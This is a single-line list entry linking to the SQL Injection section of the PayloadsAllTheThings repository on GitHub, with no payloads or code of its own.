- PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
